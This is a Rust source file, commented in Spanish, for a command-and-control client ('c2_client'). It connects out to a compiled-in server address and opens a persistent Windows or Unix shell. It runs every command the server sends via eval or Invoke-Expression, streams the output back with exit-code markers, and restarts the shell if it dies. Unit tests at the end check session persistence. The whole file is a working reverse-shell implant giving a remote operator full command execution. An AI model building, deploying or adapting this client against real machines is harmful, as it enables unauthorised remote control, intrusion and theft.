use std::io;
use std::process::Stdio;
use std::time::Duration;
use tokio::io::{AsyncBufReadExt, AsyncRead, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::TcpStream;
use tokio::process::{Child, ChildStdin, Command};
use tokio::sync::{mpsc, watch};
use tokio::task::JoinHandle;

mod generated {
    include!(concat!(env!("OUT_DIR"), "/c2_addr.rs"));
}

#[allow(dead_code)]
#[derive(Clone, Copy)]
enum QuoteStyle {
    Posix,
    PowerShell,
    Cmd,
}

struct ShellSpec {
    program: &'static str,
    args: &'static [&'static str],
    init: Option<&'static str>,
    quote: QuoteStyle,
}

// La función queda definida en la sesión y emite el marcador con un \n previo,
// para que c2_server lo reconozca aunque el comando no termine en salto de línea.
#[cfg(not(target_os = "windows"))]
const POSIX_INIT: &str = "__c2_marker() { printf '\\n__C2_CMD_END__:%s\\n' \"$1\"; }\n";
#[cfg(target_os = "windows")]
const POWERSHELL_INIT: &str =
    "function __c2_marker([int]$code) { Write-Output ''; Write-Output \"__C2_CMD_END__:$code\" }\n";
// cmd.exe no tiene eval ni funciones: guardamos el código antes de imprimir la
// línea en blanco y el marcador. El CRLF lo tolera el parser del servidor.
const CMD_MARKER: &str = "set \"__c2_exit=%errorlevel%\"\necho(\necho __C2_CMD_END__:%__c2_exit%\n";

#[cfg(target_os = "windows")]
const SHELLS: &[ShellSpec] = &[
    ShellSpec {
        program: "pwsh.exe",
        args: &["-NoLogo", "-NoProfile", "-NonInteractive", "-Command", "-"],
        init: Some(POWERSHELL_INIT),
        quote: QuoteStyle::PowerShell,
    },
    ShellSpec {
        program: "powershell.exe",
        args: &["-NoLogo", "-NoProfile", "-NonInteractive", "-Command", "-"],
        init: Some(POWERSHELL_INIT),
        quote: QuoteStyle::PowerShell,
    },
    ShellSpec {
        program: "cmd.exe",
        args: &["/Q", "/D"],
        init: None,
        quote: QuoteStyle::Cmd,
    },
];

#[cfg(target_os = "macos")]
const SHELLS: &[ShellSpec] = &[
    ShellSpec {
        program: "/bin/zsh",
        args: &["-f"],
        init: Some(POSIX_INIT),
        quote: QuoteStyle::Posix,
    },
    ShellSpec {
        program: "/bin/bash",
        args: &["--noprofile", "--norc"],
        init: Some(POSIX_INIT),
        quote: QuoteStyle::Posix,
    },
    ShellSpec {
        program: "/bin/sh",
        args: &[],
        init: Some(POSIX_INIT),
        quote: QuoteStyle::Posix,
    },
];

#[cfg(all(unix, not(target_os = "macos")))]
const SHELLS: &[ShellSpec] = &[ShellSpec {
    program: "sh",
    args: &[],
    init: Some(POSIX_INIT),
    quote: QuoteStyle::Posix,
}];

const IO_BUFFER_SIZE: usize = 8192;
const WRITE_CHANNEL_CAPACITY: usize = 64;
const SHELL_RESTART_DELAY: Duration = Duration::from_millis(200);

// 1. Recibe una especificación y arma el Command (todavía sin lanzar).
fn build_shell_command(spec: &ShellSpec) -> Command {
    let mut cmd = Command::new(spec.program);

    cmd.args(spec.args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true);

    // El shell y sus nietos comparten grupo: al desconectar se puede matar
    // todo junto sin tocar el grupo del propio cliente.
    #[cfg(unix)]
    cmd.process_group(0);

    cmd
}

#[cfg(unix)]
async fn terminate_child(child: &mut Child) {
    if let Some(pid) = child.id() {
        // SAFETY: pid es un hijo vivo y process_group(0) hizo que su grupo
        // tenga ese mismo id. SIGKILL al grupo limpia también a los nietos.
        unsafe {
            libc::kill(-(pid as i32), libc::SIGKILL);
        }
    }

    let _ = child.kill().await;
    let _ = child.wait().await;
}

// taskkill /T mata el árbol: el shell y los procesos que haya lanzado.
#[cfg(windows)]
async fn terminate_child(child: &mut Child) {
    if let Some(pid) = child.id() {
        let pid = pid.to_string();
        let _ = Command::new("taskkill")
            .args(["/PID", pid.as_str(), "/T", "/F"])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .await;
    }

    let _ = child.kill().await;
    let _ = child.wait().await;
}

#[cfg(not(any(unix, windows)))]
async fn terminate_child(child: &mut Child) {
    let _ = child.kill().await;
    let _ = child.wait().await;
}

// 2. Usa build_shell_command para spawnear el primer shell disponible.
fn spawn_shell() -> io::Result<(&'static ShellSpec, Child)> {
    let mut last_not_found = None;

    for spec in SHELLS {
        match build_shell_command(spec).spawn() {
            Ok(child) => return Ok((spec, child)),
            Err(e) if e.kind() == io::ErrorKind::NotFound => {
                last_not_found = Some(e);
            }
            Err(e) => return Err(e),
        }
    }

    Err(last_not_found.unwrap_or_else(|| {
        io::Error::new(io::ErrorKind::NotFound, "no hay ningún shell disponible")
    }))
}

// El servidor manda un comando por línea y no tiene framing: la única frontera
// observable es '\n'. Un envío multilínea se interpreta como varios comandos.
fn trim_command(line: &str) -> &str {
    line.trim_end_matches(['\r', '\n'])
}

fn exit_marker_code(code: i32) -> Vec<u8> {
    format!("\n__C2_CMD_END__:{code}\n").into_bytes()
}

// Lee un pipe del hijo y lo encola en el writer único del socket. Si el pipe
// o el socket se cierran, la tarea termina; main ya recibe el aviso de cierre.
async fn forward_output<R>(mut reader: R, tx_out: mpsc::Sender<Vec<u8>>)
where
    R: AsyncRead + Unpin,
{
    let mut buf = [0u8; IO_BUFFER_SIZE];

    loop {
        let n = match reader.read(&mut buf).await {
            Ok(0) | Err(_) => return,
            Ok(n) => n,
        };

        if tx_out.send(buf[..n].to_vec()).await.is_err() {
            return;
        }
    }
}

// Las comillas simples dejan el texto literal; solo hay que cerrar, escapar la
// comilla y volver a abrir. Así el marcador no se pierde si el comando tiene
// comillas sin cerrar.
fn quote_posix(command: &str) -> String {
    format!("'{}'", command.replace('\'', "'\\''"))
}

fn quote_powershell(command: &str) -> String {
    format!("'{}'", command.replace('\'', "''"))
}

fn command_input(spec: &ShellSpec, command: &str) -> String {
    match spec.quote {
        QuoteStyle::Posix => format!(
            "eval {} </dev/null; __c2_marker \"$?\"\n",
            quote_posix(command)
        ),
        QuoteStyle::PowerShell => {
            let code =
                "if ($?) { 0 } elseif ($null -ne $LASTEXITCODE) { $LASTEXITCODE } else { 1 }";
            format!(
                "Invoke-Expression {}; __c2_marker $({code})\n",
                quote_powershell(command)
            )
        }
        QuoteStyle::Cmd => format!("{command}\n{CMD_MARKER}"),
    }
}

struct ShellSession {
    child: Child,
    stdin: ChildStdin,
    spec: &'static ShellSpec,
    out_task: JoinHandle<()>,
    err_task: JoinHandle<()>,
}

// Un shell por conexión: stdout/stderr se drenan durante toda la sesión y el
// stdin queda abierto para conservar cd, export, variables y funciones.
async fn start_shell(tx_out: &mpsc::Sender<Vec<u8>>) -> io::Result<ShellSession> {
    let (spec, mut child) = spawn_shell()?;

    let mut stdin = child
        .stdin
        .take()
        .ok_or_else(|| io::Error::other("stdin del shell no disponible"))?;
    let stdout = child
        .stdout
        .take()
        .ok_or_else(|| io::Error::other("stdout del shell no disponible"))?;
    let stderr = child
        .stderr
        .take()
        .ok_or_else(|| io::Error::other("stderr del shell no disponible"))?;

    if let Some(init) = spec.init {
        let init_result = async {
            stdin.write_all(init.as_bytes()).await?;
            stdin.flush().await
        }
        .await;

        if let Err(e) = init_result {
            terminate_child(&mut child).await;
            return Err(e);
        }
    }

    let out_task = tokio::spawn(forward_output(stdout, tx_out.clone()));
    let err_task = tokio::spawn(forward_output(stderr, tx_out.clone()));

    Ok(ShellSession {
        child,
        stdin,
        spec,
        out_task,
        err_task,
    })
}

async fn write_command(stdin: &mut ChildStdin, spec: &ShellSpec, command: &str) -> io::Result<()> {
    if command.contains('\0') {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            "el comando contiene un byte NUL",
        ));
    }

    let input = command_input(spec, command);
    stdin.write_all(input.as_bytes()).await?;
    stdin.flush().await
}

async fn stop_shell(shell: &mut ShellSession) {
    terminate_child(&mut shell.child).await;
    shell.out_task.abort();
    shell.err_task.abort();
    let _ = (&mut shell.out_task).await;
    let _ = (&mut shell.err_task).await;
}

#[cfg(unix)]
fn spawn_signal_watch(shutdown_tx: watch::Sender<bool>) -> JoinHandle<()> {
    use tokio::signal::unix::{SignalKind, signal};

    tokio::spawn(async move {
        let Ok(mut terminate) = signal(SignalKind::terminate()) else {
            let _ = tokio::signal::ctrl_c().await;
            shutdown_tx.send_replace(true);
            return;
        };

        tokio::select! {
            _ = tokio::signal::ctrl_c() => {}
            _ = terminate.recv() => {}
        }

        shutdown_tx.send_replace(true);
    })
}

#[cfg(not(unix))]
fn spawn_signal_watch(shutdown_tx: watch::Sender<bool>) -> JoinHandle<()> {
    tokio::spawn(async move {
        let _ = tokio::signal::ctrl_c().await;
        shutdown_tx.send_replace(true);
    })
}

#[tokio::main]
async fn main() -> io::Result<()> {
    let addr = generated::DEFAULT_SERVER_ADDR;
    let stream = TcpStream::connect(addr).await?;
    println!("Conectado a {addr}");

    let (read_half, mut write_half) = stream.into_split();
    let mut reader = BufReader::new(read_half);

    // Un único writer serializa stdout, stderr, errores y marcas de fin.
    let (tx_out, mut rx_out) = mpsc::channel::<Vec<u8>>(WRITE_CHANNEL_CAPACITY);
    let (shutdown_tx, mut shutdown_rx) = watch::channel(false);

    let writer_shutdown = shutdown_tx.clone();
    let writer_task = tokio::spawn(async move {
        while let Some(chunk) = rx_out.recv().await {
            if write_half.write_all(&chunk).await.is_err() {
                writer_shutdown.send_replace(true);
                break;
            }
        }
    });

    let signal_task = spawn_signal_watch(shutdown_tx.clone());

    let mut shell = match start_shell(&tx_out).await {
        Ok(shell) => shell,
        Err(e) => {
            let msg = format!("[c2_client] no se pudo iniciar el shell: {e}\n");
            let _ = tx_out.send(msg.into_bytes()).await;
            drop(tx_out);
            let _ = writer_task.await;
            signal_task.abort();
            return Err(e);
        }
    };

    // Leer comandos en una tarea aparte permite detectar el cierre del socket
    // mientras el shell sigue ejecutando algo.
    let (tx_cmd, mut rx_cmd) = mpsc::channel::<String>(WRITE_CHANNEL_CAPACITY);
    let reader_shutdown = shutdown_tx.clone();
    let reader_task = tokio::spawn(async move {
        let mut line = String::new();

        loop {
            line.clear();

            match reader.read_line(&mut line).await {
                Ok(0) => {
                    reader_shutdown.send_replace(true);
                    break;
                }
                Ok(_) => {
                    let command = trim_command(&line);
                    if !command.is_empty() && tx_cmd.send(command.to_string()).await.is_err() {
                        break;
                    }
                }
                Err(e) => {
                    eprintln!("[c2_client] error leyendo comandos: {e}");
                    reader_shutdown.send_replace(true);
                    break;
                }
            }
        }
    });

    drop(shutdown_tx);
    // El receptor separado evita que el select externo consuma el aviso de
    // cierre mientras se está escribiendo un comando grande.
    let mut write_shutdown_rx = shutdown_rx.clone();

    // El shell es persistente: cada comando se escribe seguido de su marca de
    // fin. Si el proceso muere se informa y se reinicia con una sesión limpia.
    loop {
        tokio::select! {
            _ = shutdown_rx.changed() => break,
            status = shell.child.wait() => {
                let detalle = match status {
                    Ok(status) => status.to_string(),
                    Err(e) => format!("error: {e}"),
                };
                let msg = format!(
                    "\n[c2_client] el shell terminó ({detalle}); reiniciando\n"
                );
                let _ = tx_out.send(msg.into_bytes()).await;
                let _ = tx_out.send(exit_marker_code(-1)).await;

                shell.out_task.abort();
                shell.err_task.abort();
                let _ = (&mut shell.out_task).await;
                let _ = (&mut shell.err_task).await;

                tokio::time::sleep(SHELL_RESTART_DELAY).await;
                match start_shell(&tx_out).await {
                    Ok(nuevo) => shell = nuevo,
                    Err(e) => {
                        let msg = format!(
                            "\n[c2_client] no se pudo reiniciar el shell: {e}\n"
                        );
                        let _ = tx_out.send(msg.into_bytes()).await;
                        break;
                    }
                }
            }
            comando = rx_cmd.recv() => {
                let Some(command) = comando else {
                    break;
                };

                let resultado = {
                    let escritura = write_command(&mut shell.stdin, shell.spec, &command);
                    tokio::pin!(escritura);

                    tokio::select! {
                        resultado = &mut escritura => Some(resultado),
                        _ = write_shutdown_rx.changed() => None,
                    }
                };

                match resultado {
                    None => break,
                    Some(Ok(())) => {}
                    Some(Err(e)) => {
                        let msg = format!(
                            "\n[c2_client] error enviando comando: {e}\n"
                        );
                        let _ = tx_out.send(msg.into_bytes()).await;
                        let _ = tx_out.send(exit_marker_code(-1)).await;

                        stop_shell(&mut shell).await;
                        tokio::time::sleep(SHELL_RESTART_DELAY).await;
                        match start_shell(&tx_out).await {
                            Ok(nuevo) => shell = nuevo,
                            Err(e) => {
                                let msg = format!(
                                    "\n[c2_client] no se pudo reiniciar el shell: {e}\n"
                                );
                                let _ = tx_out.send(msg.into_bytes()).await;
                                break;
                            }
                        }
                    }
                }
            }
        }
    }

    stop_shell(&mut shell).await;
    drop(tx_out);
    let _ = writer_task.await;
    reader_task.abort();
    let _ = reader_task.await;
    signal_task.abort();
    let _ = signal_task.await;

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn trim_command_quita_solo_fin_de_linea() {
        assert_eq!(trim_command("  echo hola  \r\n"), "  echo hola  ");
        assert_eq!(trim_command("echo hola"), "echo hola");
        assert_eq!(trim_command("\r\n"), "");
    }

    #[test]
    fn exit_marker_incluye_el_codigo() {
        assert_eq!(exit_marker_code(7), b"\n__C2_CMD_END__:7\n".to_vec());
    }

    #[cfg(unix)]
    async fn read_until_markers(rx_out: &mut mpsc::Receiver<Vec<u8>>, cantidad: usize) -> String {
        let mut salida = String::new();

        while salida.matches("__C2_CMD_END__").count() < cantidad {
            let chunk = tokio::time::timeout(Duration::from_secs(10), rx_out.recv())
                .await
                .expect("timeout esperando el marcador")
                .expect("el shell cerró la salida");
            salida.push_str(&String::from_utf8_lossy(&chunk));
        }

        salida
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn shell_persistente_conserva_directorio_y_entorno() {
        let (tx_out, mut rx_out) = mpsc::channel(64);
        let mut shell = start_shell(&tx_out).await.unwrap();

        write_command(&mut shell.stdin, shell.spec, "cd /")
            .await
            .unwrap();
        write_command(&mut shell.stdin, shell.spec, "export C2_TEST_VAR=hola")
            .await
            .unwrap();
        write_command(&mut shell.stdin, shell.spec, "echo \"un 'valor'\"")
            .await
            .unwrap();
        write_command(&mut shell.stdin, shell.spec, "echo \"$PWD:$C2_TEST_VAR\"")
            .await
            .unwrap();

        let salida = read_until_markers(&mut rx_out, 4).await;
        assert!(salida.contains("un 'valor'"), "salida: {salida}");
        assert!(salida.contains("/:hola"), "salida: {salida}");

        stop_shell(&mut shell).await;
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn shell_persistente_emite_codigo_de_salida_por_comando() {
        let (tx_out, mut rx_out) = mpsc::channel(64);
        let mut shell = start_shell(&tx_out).await.unwrap();

        write_command(&mut shell.stdin, shell.spec, "false")
            .await
            .unwrap();
        write_command(&mut shell.stdin, shell.spec, "true")
            .await
            .unwrap();

        let salida = read_until_markers(&mut rx_out, 2).await;
        let fallo = salida.find("__C2_CMD_END__:1").expect("marcador de false");
        let exito = salida.find("__C2_CMD_END__:0").expect("marcador de true");
        assert!(fallo < exito, "salida: {salida}");

        stop_shell(&mut shell).await;
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn comando_que_lee_stdin_no_consume_el_siguiente() {
        let (tx_out, mut rx_out) = mpsc::channel(64);
        let mut shell = start_shell(&tx_out).await.unwrap();

        // cat sin argumentos leería el siguiente comando de la sesión.
        write_command(&mut shell.stdin, shell.spec, "cat")
            .await
            .unwrap();
        write_command(&mut shell.stdin, shell.spec, "echo siguiente")
            .await
            .unwrap();

        let salida = read_until_markers(&mut rx_out, 2).await;
        assert!(salida.contains("siguiente"), "salida: {salida}");

        stop_shell(&mut shell).await;
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn stop_shell_mata_comandos_en_curso() {
        let (tx_out, _rx_out) = mpsc::channel(64);
        let mut shell = start_shell(&tx_out).await.unwrap();

        write_command(&mut shell.stdin, shell.spec, "sleep 30")
            .await
            .unwrap();

        tokio::time::timeout(Duration::from_secs(5), stop_shell(&mut shell))
            .await
            .expect("stop_shell no terminó");
    }
}
